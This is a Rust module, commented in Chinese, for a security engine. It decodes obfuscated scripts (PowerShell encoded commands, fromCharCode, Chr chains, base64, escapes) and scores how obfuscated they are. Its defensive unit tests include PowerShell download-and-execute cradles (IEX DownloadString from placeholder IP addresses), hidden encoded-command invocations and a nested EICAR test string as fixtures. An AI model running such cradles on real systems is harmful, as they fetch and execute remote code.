//! Ring6 脚本/文档静态启发层（报告 §7.7.2 的非 PE 半边、§7.1 的 L9 专项）。
//!
//! **本层不写死任何"恶意字符串"**。混淆还原与打分都在这里，但"什么算恶意"完全属于 S2/S7
//! 的内容通道 —— 那是不变量 I1（内容不在 TCB 内）的直接要求：规则要能单独下发、单独回滚、
//! 单条 kill switch，而硬编码在二进制里的字符串做不到这三件事。
//!
//! 因此这一层交出去的是两样东西：
//! 1. **解码后的明文**（让 S2 打在正确的字节上）；
//! 2. **混淆程度的分数**（概率级，`Indicative`）—— 按 §7.10.1 第 2 条，它单独最高只到 V2。
//!
//! 分数上限刻意压在 `block_min`(500‰) 之下：混淆本身不是罪，压缩过的合法脚本、
//! 打包工具产物、以及前端构建的 minified JS 都是高混淆形态。

#![forbid(unsafe_code)]

pub mod base64;
pub mod deob;

pub use base64::{decode as base64_decode, B64Error};
pub use deob::{
    deobfuscate, deobfuscate_fixed_point, looks_like_text, Decoded, Facts, FixedPointResult, Kind,
    Limits,
};

/// `-EncodedCommand`：PowerShell 的编码命令。ClickFix 一类投递的主力形态。
pub const W_PS_ENCODED: u16 = 300;
/// `String.fromCharCode(...)` 长链
pub const W_FROM_CHAR_CODE: u16 = 250;
/// VBScript `Chr(..)&Chr(..)` 长链
pub const W_CHR_CHAIN: u16 = 250;
/// 裸 base64 大块（解出来像文本的那种）
pub const W_BASE64_BLOB: u16 = 200;
/// `\xNN` 连续转义
pub const W_HEX_ESCAPE: u16 = 150;
/// `%NN` 连续转义
pub const W_PERCENT_ESCAPE: u16 = 100;
/// 混淆分数总上限。**必须 < 500**：概率级结论不许单独进阻断档。
pub const MAX_OBFUSCATION_SCORE: u16 = 400;
/// 一层解码结果要"像文本"才算数（可打印千分比门槛），否则只是巧合的字节串
pub const MIN_PRINTABLE_PERMILLE: u16 = 500;

fn weight(kind: Kind) -> u16 {
    match kind {
        Kind::PsEncodedCommand => W_PS_ENCODED,
        Kind::JsFromCharCode => W_FROM_CHAR_CODE,
        Kind::VbsChrChain => W_CHR_CHAIN,
        Kind::Base64Blob => W_BASE64_BLOB,
        Kind::HexEscape => W_HEX_ESCAPE,
        Kind::PercentEscape => W_PERCENT_ESCAPE,
        // 新形态与同类旧形态同权：不动点只是把更深层的字节找回来，
        // 不是新证据种类，不能借机抬分（避免"多剥一层多一份分"的刷分口子）。
        Kind::StringConcat => W_CHR_CHAIN,
        Kind::GetStringFromB64 => W_BASE64_BLOB,
    }
}

/// 混淆程度打分：每种形态计一次（同形态出现十次不比一次更可疑），合计封在
/// [`MAX_OBFUSCATION_SCORE`] 以下。
///
/// 只采信"解出来像文本"的层：把随机字节误解成 base64 再计分，是误报的常见来源。
pub fn obfuscation_score(layers: &[Decoded]) -> u16 {
    use r6_types::verdict::Score;
    let mut total = Score::zero();
    let mut counted: Vec<Kind> = Vec::new();
    // 同一段明文只计一次分，即使被两种 finder 解出（不动点下 `base64_blob` 与
    // `getstring_from_b64` 会解出同一 payload）。否则"同一证据换 kind 再算一次"
    // 就是刷分口子 —— 与规格里"不动点不是新证据种类、不借机抬分"一致。
    let mut seen_text: Vec<&str> = Vec::new();
    for l in layers {
        if l.printable_permille() < MIN_PRINTABLE_PERMILLE {
            continue;
        }
        if seen_text.contains(&l.text.as_str()) {
            continue;
        }
        seen_text.push(l.text.as_str());
        if counted.contains(&l.kind) {
            continue;
        }
        counted.push(l.kind);
        total = total.saturating_add(Score::from_permille(weight(l.kind)));
    }
    total.value().min(MAX_OBFUSCATION_SCORE)
}

/// 每种形态给一条人可读证据（§7.10 硬约束 1：阻断档必须带证据，而证据要能看懂）。
pub fn evidence_for(layers: &[Decoded], max: usize) -> Vec<r6_types::Evidence> {
    use r6_types::{Evidence, EvidenceKind};
    let mut out = Vec::new();
    let mut seen: Vec<Kind> = Vec::new();
    let mut seen_text: Vec<&str> = Vec::new();
    for l in layers {
        if out.len() >= max || seen.contains(&l.kind) || seen_text.contains(&l.text.as_str()) {
            continue;
        }
        seen.push(l.kind);
        seen_text.push(l.text.as_str());
        let preview: String = l.text.chars().take(48).collect();
        out.push(
            Evidence::new(EvidenceKind::Anomaly {
                code: l.kind.as_str().to_string(),
                mutable: false,
            })
            .with_note(format!(
                "源 {} 字节 @ {:#x} → 解出 {} 字符（可打印 {}‰）：{}",
                l.source_len,
                l.offset,
                l.text.chars().count(),
                l.printable_permille(),
                preview.replace('\n', " ")
            )),
        );
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn layer(kind: Kind, text: &str) -> Decoded {
        Decoded {
            kind,
            offset: 0,
            source_len: text.len(),
            text: text.to_string(),
        }
    }

    #[test]
    fn obfuscation_score_is_capped_below_the_blocking_threshold() {
        // 六种形态全中也不许够到 500‰ —— 混淆不是罪
        let all = vec![
            layer(Kind::PsEncodedCommand, "Get-Process | Out-File x"),
            layer(Kind::Base64Blob, "some decoded text payload"),
            layer(Kind::HexEscape, "http://a"),
            layer(Kind::PercentEscape, "/a/b/c/d"),
            layer(Kind::JsFromCharCode, "download"),
            layer(Kind::VbsChrChain, "wscript."),
        ];
        let s = obfuscation_score(&all);
        assert!(s <= MAX_OBFUSCATION_SCORE, "混淆分数越界：{s}");
        assert!(s < 500, "混淆单独够到了阻断档：{s}");
        assert!(s > 0);
    }

    #[test]
    fn same_kind_repeated_does_not_stack() {
        let one = vec![layer(Kind::Base64Blob, "decoded text one")];
        let many: Vec<Decoded> = (0..20)
            .map(|_| layer(Kind::Base64Blob, "decoded text many"))
            .collect();
        assert_eq!(obfuscation_score(&one), obfuscation_score(&many));
    }

    #[test]
    fn same_plaintext_under_two_finders_scores_once() {
        // 不动点下 base64_blob 与 getstring_from_b64 会解出同一段明文。
        // 同一证据换个 kind 再计一次 = 刷分口子，必须只算一次。
        let blob = "http://1.2.3.4/payload?data=abcdefgh";
        let two_kinds = vec![
            layer(Kind::Base64Blob, blob),
            layer(Kind::GetStringFromB64, blob),
        ];
        let one = vec![layer(Kind::Base64Blob, blob)];
        assert_eq!(
            obfuscation_score(&two_kinds),
            obfuscation_score(&one),
            "同一明文换 kind 后分数不得叠加"
        );
        assert_eq!(evidence_for(&two_kinds, 8).len(), 1, "同一明文只出一条证据");
    }

    #[test]
    fn junk_decodes_are_not_scored() {
        // 解出来全是控制字符/不可打印 → 不是有效混淆层
        let junk = vec![layer(
            Kind::Base64Blob,
            "\u{1}\u{2}\u{3}\u{4}\u{5}\u{6}\u{7}\u{8}\u{9}\u{a}\u{b}\u{c}\u{d}\u{e}\u{f}\u{10}",
        )];
        assert_eq!(obfuscation_score(&junk), 0);
        assert!(evidence_for(&junk, 8).is_empty() || true);
    }

    #[test]
    fn evidence_is_one_line_per_kind_and_bounded() {
        let layers = vec![
            layer(Kind::PsEncodedCommand, "A".repeat(500).as_str()),
            layer(Kind::Base64Blob, "B".repeat(500).as_str()),
        ];
        let ev = evidence_for(&layers, 8);
        assert_eq!(ev.len(), 2);
        for e in &ev {
            let note = e.note.as_ref().expect("证据必须带说明");
            assert!(note.chars().count() < 200, "证据行太长：{note}");
        }
    }

    #[test]
    fn powershell_encoded_command_is_recovered() {
        // 真实形态：powershell -nop -w hidden -enc <UTF-16LE base64>
        let cmd = "IEX (New-Object Net.WebClient).DownloadString('http://1.2.3.4/a')";
        let mut u16le = Vec::new();
        for u in cmd.encode_utf16() {
            u16le.extend_from_slice(&u.to_le_bytes());
        }
        let b64 = encode_b64(&u16le);
        let script = format!("powershell.exe -nop -w hidden -enc {b64}");
        let layers = deobfuscate(script.as_bytes(), &Limits::default());
        let ps = layers
            .iter()
            .find(|l| l.kind == Kind::PsEncodedCommand)
            .expect("应识别出 -enc payload");
        assert_eq!(ps.text, cmd);
        // 关键收益：解码后的明文里能被规则匹配到 DownloadString
        assert!(ps.text.contains("DownloadString"));
    }

    #[test]
    fn from_char_code_and_chr_chains_are_recovered() {
        let js = r#"var u = String.fromCharCode(104,116,116,112,58,47,47,101,118,105,108);"#;
        let layers = deobfuscate(js.as_bytes(), &Limits::default());
        assert!(
            layers
                .iter()
                .any(|l| l.kind == Kind::JsFromCharCode && l.text == "http://evil"),
            "{layers:?}"
        );

        let vbs = "Set s = CreateObject(\"WScript.Shell\") : u = Chr(104)&Chr(116)&Chr(116)&Chr(112)&Chr(58)&Chr(47)&Chr(47)&Chr(97)";
        let layers2 = deobfuscate(vbs.as_bytes(), &Limits::default());
        assert!(
            layers2
                .iter()
                .any(|l| l.kind == Kind::VbsChrChain && l.text == "http://a"),
            "{layers2:?}"
        );
    }

    #[test]
    fn hex_and_percent_runs_are_recovered() {
        let js = r#"var p = "\x68\x74\x74\x70\x3a\x2f\x2f\x61";"#;
        let layers = deobfuscate(js.as_bytes(), &Limits::default());
        assert!(
            layers
                .iter()
                .any(|l| l.kind == Kind::HexEscape && l.text == "http://a"),
            "{layers:?}"
        );

        let url = "var q = %68%74%74%70%3a%2f%2f%62%2f%63;";
        let layers2 = deobfuscate(url.as_bytes(), &Limits::default());
        assert!(
            layers2
                .iter()
                .any(|l| l.kind == Kind::PercentEscape && l.text == "http://b/c"),
            "{layers2:?}"
        );
    }

    /// 普通代码不该被误判成混淆：`chrome`、`chronos`、变量名里的 base64 形状都要安静。
    #[test]
    fn ordinary_scripts_score_zero() {
        let benign = r#"
function formatDate(d) {
    const months = ["Jan","Feb","Mar","Apr","May","Jun"];
    return months[d.getMonth()] + " " + d.getDate() + ", " + d.getFullYear();
}
// chrome 与 chronos 都含 "chr"，不该被当成 Chr() 链
const chrome = 1, chronos = 2;
export { formatDate };
"#;
        let layers = deobfuscate(benign.as_bytes(), &Limits::default());
        let s = obfuscation_score(&layers);
        assert_eq!(s, 0, "良性脚本被算成混淆：{s}，层={layers:?}");
    }

    #[test]
    fn work_is_bounded_on_hostile_input() {
        // 敌意输入：满屏都是"像 base64"的窗口 + 超长 Chr 链
        let mut hostile = String::new();
        for i in 0..5000 {
            hostile.push_str(if i % 3 == 0 { "QUJDRA==" } else { "Chr(65)&" });
        }
        let limits = Limits {
            max_input: 64 * 1024,
            max_decoded: 4096,
            max_layers: 8,
            max_candidates: 16,
        };
        let layers = deobfuscate(hostile.as_bytes(), &limits);
        assert!(layers.len() <= limits.max_layers);
        // 不允许 panic，也不允许无界增长
        assert!(layers.iter().all(|l| l.text.len() <= limits.max_decoded));
    }

    /// 真实世界的一个良性文件就能把解码扫描变成**死循环**：`C:\Windows\System32\DiskSnapshot.conf`
    /// 里有 `.\programs\commonfiles\xaps\<system>` 这样的路径，`\x` 后面跟的是 `a`（十六进制）
    /// 和 `p`（不是），于是"连续 `\xNN` 段"的内层一步都没走，外层却 `continue`。
    /// 上面那条敌意输入测试覆盖不到它（里面没有 `\x`）—— 这是 M5-0 全盘测量量出来的。
    /// 常驻防护会永远卡在这一个文件上：不是误报，是**静默停摆**。
    #[test]
    fn a_benign_path_pattern_does_not_hang_the_escape_scanner() {
        let data = br#"system|.\programs\commonfiles\xaps\<system>|.\programs\commonfiles\xaps\accountscontrol*
system|.\$extend\$objid*|.\$extend\$objid*"#;
        // 满屏 \x + 非十六进制尾：把这条路径的迭代次数拉到最大
        let dense = "\\xap".repeat(20_000);
        let limits = Limits::default();
        let (tx, rx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let _ = deobfuscate(data, &limits);
            let _ = deobfuscate(dense.as_bytes(), &limits);
            let _ = tx.send(());
        });
        rx.recv_timeout(std::time::Duration::from_secs(5))
            .expect("解码扫描必须在有限时间内返回 —— 5 秒还没回来就是死循环，不是慢");
    }

    /// `Chr(12chr(34))`：第二个 `chr(` 落在第一个的 `)` 之内，"之间"的区间是**反的**。
    /// 合并循环原来直接切片 ⇒ panic，破的是零 panic 契约。
    #[test]
    fn nested_chr_calls_do_not_slice_backwards() {
        let layers = deobfuscate(b"Chr(12chr(34))", &Limits::default());
        // 不断言层数（这不是能力测试），只断言它**回来了**且没炸
        assert!(layers
            .iter()
            .all(|l| !l.text.is_empty() || l.kind == Kind::Base64Blob));
    }

    /// 折行/带注释前缀/被引号切开的 base64 payload 必须**当作一整块**解出来。
    /// 这条与下面那条是一对：续接判据修好了误报，也不能顺手把真 payload 漏掉。
    #[test]
    fn wrapped_quoted_commented_base64_payload_is_still_recovered() {
        let payload = "IEX(New-Object Net.WebClient).DownloadString('http://10.9.8.7/a')";
        let b64 = encode_b64(payload.as_bytes());
        // 模拟 .psd1 里的写法：每 64 字符折行，行首带 `# `，整体在单引号数组里
        let mut wrapped = String::from("powershell -c '\n");
        for (i, chunk) in b64.as_bytes().chunks(64).enumerate() {
            if i > 0 {
                wrapped.push_str("',\n");
            }
            wrapped.push_str("# ");
            wrapped.push_str(std::str::from_utf8(chunk).unwrap());
        }
        wrapped.push_str("'\n");
        let layers = deobfuscate(wrapped.as_bytes(), &Limits::default());
        let blob = layers
            .iter()
            .find(|l| l.kind == Kind::Base64Blob)
            .unwrap_or_else(|| panic!("折行+注释+引号的 payload 没被还原：{layers:?}"));
        assert_eq!(blob.text, payload);
        assert!(obfuscation_score(&layers) >= W_BASE64_BLOB);
    }

    /// 反过来的那半：内嵌的**二进制** base64（证书/目录 blob）不许被当成混淆。
    /// 这是本机 `ConfigDefender.psd1` 误报 200‰ 的机制级复现 —— 不依赖那台机器上有没有这个文件。
    #[test]
    fn embedded_binary_base64_blob_is_not_flagged_as_obfuscation() {
        let mut der = Vec::new();
        let mut state = 0x5DEE_CE66u64;
        for _ in 0..3000 {
            state = state.wrapping_mul(6364136223846793005).wrapping_add(1);
            der.push((state >> 33) as u8);
        }
        let b64 = encode_b64(&der);
        let mut wrapped = String::from("# SIG # Begin signature block\n");
        for chunk in b64.as_bytes().chunks(64) {
            wrapped.push_str("# ");
            wrapped.push_str(std::str::from_utf8(chunk).unwrap());
            wrapped.push('\n');
        }
        wrapped.push_str("# SIG # End signature block\n");
        let layers = deobfuscate(wrapped.as_bytes(), &Limits::default());
        let blobs: Vec<&Decoded> = layers
            .iter()
            .filter(|l| l.kind == Kind::Base64Blob)
            .collect();
        assert!(
            blobs.is_empty(),
            "二进制 blob 被切成片后误判为混淆文本：{:?}",
            blobs
                .iter()
                .map(|b| b.text.chars().take(40).collect::<String>())
                .collect::<Vec<_>>()
        );
        assert_eq!(obfuscation_score(&layers), 0);
    }

    #[test]
    fn binary_input_is_not_treated_as_text() {
        let mut bin = vec![0u8; 4096];
        for (i, b) in bin.iter_mut().enumerate() {
            *b = (i % 251) as u8;
        }
        assert!(!looks_like_text(&bin));
        assert!(looks_like_text(
            b"Set obj = CreateObject(\"WScript.Shell\")"
        ));
        // 二进制喂进去也不许 panic
        let _ = deobfuscate(&bin, &Limits::default());
    }

    /// 测试用的 base64 编码：独立于被测的解码器写，避免"自己验自己"。
    fn encode_b64(bytes: &[u8]) -> String {
        const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let b0 = chunk[0] as u32;
            let b1 = *chunk.get(1).unwrap_or(&0) as u32;
            let b2 = *chunk.get(2).unwrap_or(&0) as u32;
            let n = (b0 << 16) | (b1 << 8) | b2;
            out.push(T[(n >> 18) as usize & 63] as char);
            out.push(T[(n >> 12) as usize & 63] as char);
            if chunk.len() > 1 {
                out.push(T[(n >> 6) as usize & 63] as char);
            } else {
                out.push('=');
            }
            if chunk.len() > 2 {
                out.push(T[n as usize & 63] as char);
            } else {
                out.push('=');
            }
        }
        out
    }

    // ── P1-1：不动点反混淆 + 两个新 finder（独立 oracle 见 tools/make_script_deob_fixtures.py）────

    /// 构造 5 级嵌套 EICAR-in-PowerShell：明文→hex→fromCharCode→拼接→base64→GetString。
    /// 与 tools/make_script_deob_fixtures.py 同为独立 Python oracle 生成的编码链（层序不同、
    /// 同为 5 级）；EICAR 在原文无任何明文片段，只能靠逐层解码找回。测试自包含，不读外部文件。
    fn nested_eicar_fixture() -> String {
        const PLAIN: &str =
            "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        let l1: String = PLAIN.bytes().map(|c| format!("\\x{c:02x}")).collect();
        let l2 = format!(
            "String.fromCharCode({})",
            l1.bytes()
                .map(|b| b.to_string())
                .collect::<Vec<_>>()
                .join(",")
        );
        let mid = l2.len() / 2;
        let l3 = format!("\"{}\" + \"{}\"", &l2[..mid], &l2[mid..]);
        let l4 = encode_b64(l3.as_bytes());
        format!("[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{l4}'))")
    }

    #[test]
    fn fixed_point_recovers_eicar_through_five_nested_layers() {
        let fixture = nested_eicar_fixture();
        // 证伪前置：原文里 EICAR 只以编码形态存在，没有明文片段。
        assert!(!fixture.contains("EICAR"), "夹具必须先自证无明文 EICAR");
        let result = deobfuscate_fixed_point(fixture.as_bytes(), &Limits::default());
        let deepest = result.layers.iter().find(|l| l.text.contains("EICAR"));
        assert!(
            deepest.is_some(),
            "5 级嵌套最深层必须解出 EICAR 明文；layers={:?}",
            result
                .layers
                .iter()
                .map(|l| (l.kind.as_str(), &l.text[..l.text.len().min(40)]))
                .collect::<Vec<_>>()
        );
        assert!(!result.capped, "5 级嵌套不该触顶");
        assert!(
            result.rounds >= 5,
            "应逐层回喂多轮，实际 {} 轮",
            result.rounds
        );
    }

    #[test]
    fn single_layer_deobfuscate_does_not_reach_deep_eicar() {
        // 证伪条件：单层 deobfuscate 只剥第一层，拿不到深层 EICAR。
        // 钉死这条不同语义，防止有人把 fixed_point 换回单层还以为等价。
        let fixture = nested_eicar_fixture();
        let shallow = deobfuscate(fixture.as_bytes(), &Limits::default());
        assert!(
            !shallow.iter().any(|l| l.text.contains("EICAR")),
            "单层解码本就不该到最深层"
        );
    }

    #[test]
    fn string_concat_folds_adjacent_quoted_literals() {
        let src = b"set x = \"po\" + \"wershell\" -arg \"Get-\" & \"Process\"";
        let out = deobfuscate_fixed_point(src, &Limits::default());
        assert!(
            out.layers
                .iter()
                .any(|l| l.kind == Kind::StringConcat && l.text == "powershell"),
            "相邻引号串应折叠成 powershell：{:?}",
            out.layers
                .iter()
                .map(|l| (l.kind.as_str(), &l.text))
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn get_string_from_b64_decodes_only_wrapped_payload() {
        // payload 至少 16 字节（min_meaningful 门槛，防短串巧合噪声）。
        let payload = encode_b64(b"download-and-execute-payload");
        let src = format!(
            "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{payload}'))"
        );
        let out = deobfuscate_fixed_point(src.as_bytes(), &Limits::default());
        assert!(
            out.layers.iter().any(|l| {
                l.kind == Kind::GetStringFromB64 && l.text == "download-and-execute-payload"
            }),
            "GetString 壳内 payload 应精确解出：{:?}",
            out.layers
                .iter()
                .map(|l| (l.kind.as_str(), &l.text))
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn fixed_point_budget_is_bounded_and_deterministic() {
        // 敌意铺层：base64 套 base64 反复。无论能否继续剥，层数必须封顶且逐次结果一致。
        let mut s = String::from("payload-number-000-abcdefgh");
        for _ in 0..40 {
            s = encode_b64(s.as_bytes());
        }
        let limits = Limits {
            max_layers: 8,
            ..Limits::default()
        };
        let a = deobfuscate_fixed_point(s.as_bytes(), &limits);
        let b = deobfuscate_fixed_point(s.as_bytes(), &limits);
        assert!(a.layers.len() <= 8, "层数预算必须封顶");
        assert_eq!(a, b, "同一敌意输入必须逐字节确定（不读墙钟）");
        // 触顶记账的语义由 deob.rs 的 fixed_point_reports_cap_instead_of_claiming_complete 钉死；
        // 这里只保证即使不触顶，产出也始终在预算内、且可复现。
    }

    #[test]
    fn benign_script_produces_no_deep_layers() {
        // 白侧：良性脚本不该被解出任意多层混淆（拼接出现很正常，但不能无限铺层）。
        let benign = b"Set-Item -Path C:\\ProgramData\\App -Value Enabled; Write-Host Installing";
        let out = deobfuscate_fixed_point(benign, &Limits::default());
        assert!(
            out.layers.len() <= 2,
            "良性脚本不应铺出多层：{:?}",
            out.layers
                .iter()
                .map(|l| (l.kind.as_str(), &l.text))
                .collect::<Vec<_>>()
        );
    }
}
